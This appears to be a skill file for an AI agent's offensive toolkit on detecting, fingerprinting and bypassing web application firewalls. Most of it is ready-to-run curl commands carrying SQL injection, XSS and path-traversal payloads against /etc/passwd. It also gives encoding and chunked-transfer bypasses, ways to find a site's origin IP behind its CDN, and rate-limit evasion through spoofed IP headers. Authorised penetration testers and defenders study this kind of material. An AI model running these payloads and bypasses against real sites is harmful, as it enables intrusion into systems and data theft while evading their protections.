---
name: waf-detection-fingerprinting
description: WAF detection, fingerprinting, and bypass enumeration techniques for identifying and characterizing web application firewalls. Use when identifying WAF presence, fingerprinting WAF vendors, planning WAF bypass strategies, or testing WAF rule effectiveness.
---

# WAF Detection & Fingerprinting

Identifying whether a WAF is present, which vendor it is, and what rules it enforces is critical before exploitation. Payloads that work against unprotected applications will fail against a WAF unless crafted to bypass its rules.

## Phase 1: WAF Detection

### wafw00f

```bash
wafw00f http://target.com
wafw00f https://target.com -v
wafw00f http://target.com -a        # Test all WAF signatures
wafw00f -l targets.txt -o waf_results.txt
```

### Nmap WAF Detection

```bash
nmap -p 80,443 --script http-waf-detect target.com
nmap -p 80,443 --script http-waf-fingerprint target.com
nmap -p 80,443 --script http-waf-detect,http-waf-fingerprint \
  --script-args http-waf-detect.aggro,http-waf-fingerprint.intensive target.com
```

### Manual Detection via Response Analysis

```bash
# Baseline normal request
curl -sI http://target.com/

# Trigger WAF with attack payloads
curl -sI "http://target.com/?id=1' OR '1'='1"
curl -sI "http://target.com/?q=<script>alert(1)</script>"
curl -sI "http://target.com/?file=../../etc/passwd"
curl -sI "http://target.com/?cmd=;cat /etc/passwd"

# Compare: 403, 406, 429, 501 responses indicate WAF
# Check for WAF-specific cookies
curl -sI http://target.com/ | grep -i "Set-Cookie"
# Look for: __cfduid, __cf_bm (Cloudflare), AWSALB (AWS),
# TS01* (F5), citrix_ns_id (Citrix), visid_incap (Imperva)

# Timing analysis (WAFs add latency to blocked requests)
time curl -s "http://target.com/" > /dev/null
time curl -s "http://target.com/?id=1' OR '1'='1" > /dev/null
```

## Phase 2: WAF Vendor Identification

### Cloudflare

```bash
curl -sI http://target.com/ | grep -iE "(cf-ray|cf-cache|__cfduid|__cf_bm|cloudflare)"
# Headers: cf-ray, cf-cache-status | Server: cloudflare
# Cookies: __cfduid, __cf_bm, cf_clearance
# Block page: "Attention Required!" / "Error 1020 - Access Denied"
# JS Challenge: "/cdn-cgi/challenge-platform/"
```

### Akamai

```bash
curl -sI http://target.com/ | grep -iE "(akamai|aka|x-akamai|x-check)"
# Server: AkamaiGHost | Cookies: AKA_A2, _abck, bm_sz
# Block: "Access Denied" with Reference ID
```

### AWS WAF

```bash
curl -sI http://target.com/ | grep -iE "(x-amzn|x-amz|aws|awselb)"
# Headers: x-amzn-RequestId, x-amz-cf-id | Cookies: AWSALB, aws-waf-token
# May be behind CloudFront (Server: CloudFront, X-Amz-Cf-Pop)
```

### ModSecurity (OWASP CRS)

```bash
curl -sI "http://target.com/?id=1'+OR+'1'='1" | grep -iE "(mod_security|modsec)"
# Error: "ModSecurity Action" or 406 Not Acceptable
# Server: Apache/2.4.x (mod_security/2.x.x)
```

### F5 BIG-IP ASM

```bash
curl -sI http://target.com/ | grep -iE "(bigip|big-ip|f5|TS01|BIGipServer)"
# Cookies: BIGipServer*, TS01*, LastMRH_Session
# Block: "The requested URL was rejected" + Support ID
# Decode F5 cookie for backend IP:
# echo '1677787402' | python3 -c "import sys; n=int(sys.stdin.read()); print('.'.join([str((n>>(8*i))&255) for i in range(4)]))"
```

### Imperva (Incapsula)

```bash
curl -sI http://target.com/ | grep -iE "(incap|visid_incap|incap_ses|imperva)"
# Cookies: visid_incap_*, incap_ses_* | Headers: X-CDN, X-Iinfo
# Block: "Incapsula incident ID" or "Powered by Imperva"
```

### Other WAFs

```bash
# Sucuri: X-Sucuri-ID, Server: Sucuri/Cloudproxy
# Barracuda: barra_counter_session, BNI__BARRACUDA_LB_COOKIE
# Fortinet: FORTIWAFSID cookie
# Citrix NetScaler: ns_af, citrix_ns_id, NSC_* cookies
# Radware: X-SL-CompState header
```

### Nuclei WAF Templates

```bash
# Nuclei WAF detection templates
nuclei -u http://target.com -t http/technologies/waf-detect/ -o nuclei-waf-results.txt

# Nuclei with multiple WAF-related templates
nuclei -u http://target.com -tags waf -o nuclei-waf-tags.txt
```

## Recommended Tools

| Tool | Purpose | Install |
|------|---------|---------|
| wafw00f | WAF detection and fingerprinting | `pip install wafw00f` |
| nmap http-waf-detect | NSE-based WAF detection | `apt install nmap` |
| nmap http-waf-fingerprint | NSE-based WAF fingerprinting | `apt install nmap` |
| nuclei WAF templates | Template-based WAF detection | `go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest` |
| **nomore403** | Bypass 403 restrictions | `go install github.com/devploit/nomore403@latest` |
| **cdncheck** | Identify CDN/WAF technology | `go install github.com/projectdiscovery/cdncheck/cmd/cdncheck@latest` |

> See `/skills/00-tools-reference/SKILL.md` for full tool documentation.

## Phase 3: Common WAF Bypass Techniques

### URL Encoding Bypasses

```bash
# Double URL encoding (WAF decodes once, app decodes twice)
# ' -> %2527    < -> %253C
curl "http://target.com/?id=1%2527+OR+%25271%2527=%25271"

# Triple encoding
curl "http://target.com/?id=1%252527+OR+%2525271%252527=%2525271"

# Mixed encoding
curl "http://target.com/?id=1%27+O%52+%271%27=%271"
```

### Unicode and UTF-8 Bypasses

```bash
# Unicode: < -> \u003c  > -> \u003e  ' -> \u0027
curl "http://target.com/?q=\u003cscript\u003ealert(1)\u003c/script\u003e"

# UTF-8 overlong: / -> %c0%af  . -> %c0%ae
curl "http://target.com/?file=%c0%ae%c0%ae%c0%af%c0%ae%c0%ae%c0%afetc%c0%afpasswd"
```

### Case Alternation and Comment Injection

```bash
curl "http://target.com/?id=1' uNiOn SeLeCt 1,2,3--"
curl "http://target.com/?id=1' UN/**/ION SEL/**/ECT 1,2,3--"
curl "http://target.com/?id=1'/*!UNION*//*!SELECT*/1,2,3--"
curl "http://target.com/?id=1'/**/OR/**/1=1--"

# MySQL version-specific comments
curl "http://target.com/?id=1' /*!50000UNION*/ /*!50000SELECT*/ 1,2,3--"

# XSS case alternation
curl "http://target.com/?q=<ScRiPt>alert(1)</ScRiPt>"
curl "http://target.com/?q=<img SrC=x oNeRrOr=alert(1)>"
```

### Null Bytes and Whitespace

```bash
# Null byte injection
curl "http://target.com/?id=1%00' OR '1'='1"
curl "http://target.com/?file=../../etc/passwd%00.jpg"

# Tab, newline, carriage return (breaks regex patterns)
curl "http://target.com/?id=1'%09OR%09'1'='1"
curl "http://target.com/?id=1'%0aOR%0a'1'='1"
curl "http://target.com/?id=1'%0dOR%0d'1'='1"
```

### Protocol-Level Bypasses

```bash
# Chunked transfer encoding (WAF may not inspect chunked bodies)
curl -X POST http://target.com/search \
  -H "Transfer-Encoding: chunked" \
  -d $'7\r\nid=1\' \r\n8\r\nOR \'1\'=\r\n4\r\n\'1\'\r\n0\r\n\r\n'

# HTTP/2 (some WAFs don't fully inspect)
curl --http2 "http://target.com/?id=1' OR '1'='1"

# Content-type manipulation (WAF inspects form data but not JSON)
curl -X POST -H "Content-Type: application/json" \
  -d '{"id":"1'\'' OR '\''1'\''='\''1"}' http://target.com/api/search

# Multipart form data
curl -X POST -F "id=1' OR '1'='1" http://target.com/search

# Parameter pollution
curl "http://target.com/?id=1&id=1'+OR+'1'='1"

# HTTP method override
curl -X POST -H "X-HTTP-Method-Override: PUT" \
  -d "id=1' OR '1'='1" http://target.com/api/resource
```

## Phase 4: Origin IP Discovery

Bypass CDN/WAF by finding the origin server's real IP and connecting directly.

### DNS History and Mail Headers

```bash
# SecurityTrails DNS history
curl -s "https://api.securitytrails.com/v1/history/target.com/dns/a" \
  -H "apikey: YOUR_API_KEY" | jq '.records[].values[].ip'

# Test if historical IPs still respond
for ip in $(cat historical_ips.txt); do
  curl -sk --resolve "target.com:443:$ip" "https://target.com/" \
    -o /dev/null -w "$ip -> %{http_code}\n"
done

# MX records may share IP with web server
dig MX target.com +short
dig A $(dig MX target.com +short | head -1 | awk '{print $2}') +short
# Trigger email (password reset, contact form) and check Received: headers
```

### Shodan, Censys, and Subdomain Enumeration

```bash
# Find the target's SSL cert on non-CDN IPs
shodan search "ssl.cert.subject.CN:target.com" --fields ip_str,port,org
shodan search "http.title:\"Target Corp\" -org:Cloudflare -org:Akamai"
censys search "services.tls.certificates.leaf.names: target.com"

# Direct-connect subdomains
for sub in "direct" "origin" "backend" "real" "old" "legacy" \
  "origin-www" "www2" "server" "node1" "web1"; do
  ip=$(dig +short "${sub}.target.com" 2>/dev/null)
  if [ -n "$ip" ]; then echo "${sub}.target.com -> $ip"; fi
done

# Favicon hash search on Shodan
curl -s http://target.com/favicon.ico | python3 -c "
import mmh3, sys, codecs
data = sys.stdin.buffer.read()
print(mmh3.hash(codecs.encode(data, 'base64')))"
# Search: http.favicon.hash:HASH_VALUE
```

## Phase 5: Rate Limit Analysis

```bash
# Detect rate limit threshold
for i in $(seq 1 100); do
  code=$(curl -s -o /dev/null -w "%{http_code}" "http://target.com/login")
  if [ "$code" = "429" ] || [ "$code" = "503" ]; then
    echo "[!] Rate limited at request $i"
    curl -sI "http://target.com/login" | grep -i "retry-after"
    break
  fi
done

# Bypass via IP-spoofing headers
for i in $(seq 1 100); do
  ip="10.0.$((RANDOM % 256)).$((RANDOM % 256))"
  curl -s -H "X-Forwarded-For: $ip" "http://target.com/login" -o /dev/null \
    -w "XFF: $ip -> %{http_code}\n"
done

# Test which headers the WAF trusts
for header in "X-Forwarded-For" "X-Real-IP" "X-Originating-IP" "X-Client-IP" \
  "True-Client-IP" "CF-Connecting-IP" "X-Cluster-Client-IP" "Forwarded"; do
  code=$(curl -s -o /dev/null -w "%{http_code}" \
    -H "$header: 192.168.1.1" "http://target.com/login")
  echo "$header -> HTTP $code"
done
```

## Phase 6: WAF Rule Testing

### Character and Keyword Testing

```bash
# Test which characters are blocked
for char in "'" '"' "<" ">" ";" "|" "&" "{" "}" "(" ")"; do
  encoded=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$char'))")
  code=$(curl -s -o /dev/null -w "%{http_code}" "http://target.com/?test=${encoded}")
  if [ "$code" = "403" ] || [ "$code" = "406" ]; then
    echo "[BLOCKED] '$char' -> HTTP $code"
  else
    echo "[ALLOWED] '$char' -> HTTP $code"
  fi
done

# Test SQL keywords
for keyword in "SELECT" "UNION" "INSERT" "UPDATE" "DELETE" "DROP" "OR" "AND" \
  "EXEC" "CONCAT" "WAITFOR" "BENCHMARK" "SLEEP" "LOAD_FILE" "INFORMATION_SCHEMA"; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "http://target.com/?q=$keyword")
  echo "$keyword -> HTTP $code"
done

# Test XSS tags and events
for payload in "script" "onerror" "onload" "alert" "eval" "javascript:" \
  "<img" "<svg" "<iframe" "<object" "<embed"; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "http://target.com/?q=$payload")
  echo "$payload -> HTTP $code"
done
```

### Building Minimal Bypass Payloads

```bash
# Case variants when keywords are blocked
curl "http://target.com/?id=1' uNiOn sElEcT 1,2,3-- -"

# Comments breaking pattern matching
curl "http://target.com/?id=1' UN/**/ION SE/**/LECT 1,2,3-- -"

# Double URL encoding
curl "http://target.com/?id=1%2527%2520UNION%2520SELECT%25201,2,3--%2520-"

# XSS bypasses when <script> is blocked
curl "http://target.com/?q=<img src=x onerror=alert(1)>"
curl "http://target.com/?q=<svg/onload=alert(1)>"
curl "http://target.com/?q=<details/open/ontoggle=alert(1)>"

# Path traversal bypasses when ../ is blocked
curl "http://target.com/?file=....//....//etc/passwd"
curl "http://target.com/?file=..%252f..%252fetc/passwd"
```

## Quick Reference

### WAF Signatures

| WAF | Headers/Cookies | Block Page |
|-----|----------------|------------|
| Cloudflare | `cf-ray`, `Server: cloudflare`, `__cfduid` | Error 1020 |
| Akamai | `X-Akamai-*`, `AKA_A2`, `_abck` | "Access Denied" + Ref ID |
| AWS WAF | `x-amzn-RequestId`, `AWSALB` | "Request blocked" |
| ModSecurity | `Server: *mod_security*` | 406 / "ModSecurity Action" |
| F5 BIG-IP | `BIGipServer*`, `TS01*` | "URL was rejected" |
| Imperva | `visid_incap_*`, `incap_ses_*` | "Incapsula incident ID" |
| Sucuri | `X-Sucuri-ID`, `Server: Sucuri` | "Access Denied" |
| Fortinet | `FORTIWAFSID` | "FortiWeb" block page |

### Bypass Encoding Cheat Sheet

| Technique | Original | Bypass |
|-----------|----------|--------|
| URL encoding | `'` | `%27` |
| Double encoding | `'` | `%2527` |
| Unicode | `<` | `\u003c` |
| HTML entity | `<` | `&lt;` / `&#60;` / `&#x3C;` |
| Overlong UTF-8 | `/` | `%c0%af` |
| Null byte | `' OR 1=1` | `%00' OR 1=1` |
| Tab insertion | `UNION SELECT` | `UNION%09SELECT` |
| Newline | `UNION SELECT` | `UNION%0aSELECT` |
| Comment | `UNION SELECT` | `UN/**/ION SEL/**/ECT` |
| Case toggle | `UNION SELECT` | `uNiOn SeLeCt` |
| Hex encoding | `admin` | `0x61646D696E` |
